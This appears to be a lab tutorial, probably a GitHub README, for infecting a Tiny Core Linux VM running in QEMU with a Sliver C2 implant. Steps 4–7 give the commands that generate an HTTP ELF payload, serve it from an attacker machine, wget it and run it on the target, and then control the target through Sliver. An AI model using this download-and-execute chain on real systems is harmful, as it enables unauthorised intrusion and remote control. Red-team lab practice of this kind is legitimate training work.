### Step 1: Get Qemu for Windows
- In https://www.qemu.org/download/#windows, there is a link to https://qemu.weilnetz.de/w64/  
- Get the latest version of Qemu Installer for Windows from qemu.weilnetz website, then **unzip the EXE file**
- **DO NOT need to install Qemu, you just need to unzip the EXE file.**
  
<img width="209" height="148" alt="image" src="https://github.com/user-attachments/assets/a10788f8-f2ce-423c-bb4f-b1be279814f3" />
  
  
### Step 2: Get a Tiny Core Linux for infection
- Get Tiny Core Linux, Core version from https://distro.ibiblio.org/tinycorelinux/downloads.html
  
<img width="519" height="49" alt="image" src="https://github.com/user-attachments/assets/e1088f63-4317-4cf6-a9a2-450e50b93537" />
  
  
### Step 3: Run Tiny Core Linux in Qemu
Launch command prompt:  
`cd to folder holding Qemu files`  
`qemu-system-x86_64.exe -boot d -cdrom <file path of Tiny Core Linux ISO> -m 1024`  

<img width="554" height="86" alt="image" src="https://github.com/user-attachments/assets/542388d8-05b9-4c0e-a2e0-c13e57929dc9" />
  
  
### Step 4: Prepare Sliver payload on attacker machine
Launch sliver on attacker machine > start http listener > generate http payload:  
`sudo systemctl start sliver`  
`sliver`  
`http`  
`generate --os linux --arch 386 --format elf --http <listener IP address>:80 --save example.elf`  

<img width="396" height="54" alt="image" src="https://github.com/user-attachments/assets/2facc3fe-77c4-4130-b9d2-ac1ca46850cc" />

  
### Step 5: Start python web server on attacker machine to host Sliver payload
On attacker machine, start python web server:  
`cd to folder holding example.elf`  
`python3 -m http.server 8080`
  
  
### Step 6: Infiltrate & execute Sliver payload to Tiny Core Linux in Qemu
On Tiny Core Linux in Qemu:  
`wget http://<attacker IP>:8080/example.elf`  
`chmod +x example.elf`  
`./example.elf`  
  
<img width="421" height="67" alt="image" src="https://github.com/user-attachments/assets/d2069ce0-e620-4352-949e-da01b6e1fc6e" />

### Step 7: Use Sliver C2
On Kali VM:  
type `use` then press Enter twice

<img width="870" height="144" alt="image" src="https://github.com/user-attachments/assets/deaf6603-c848-4bf7-a291-dfa5e4629d25" />

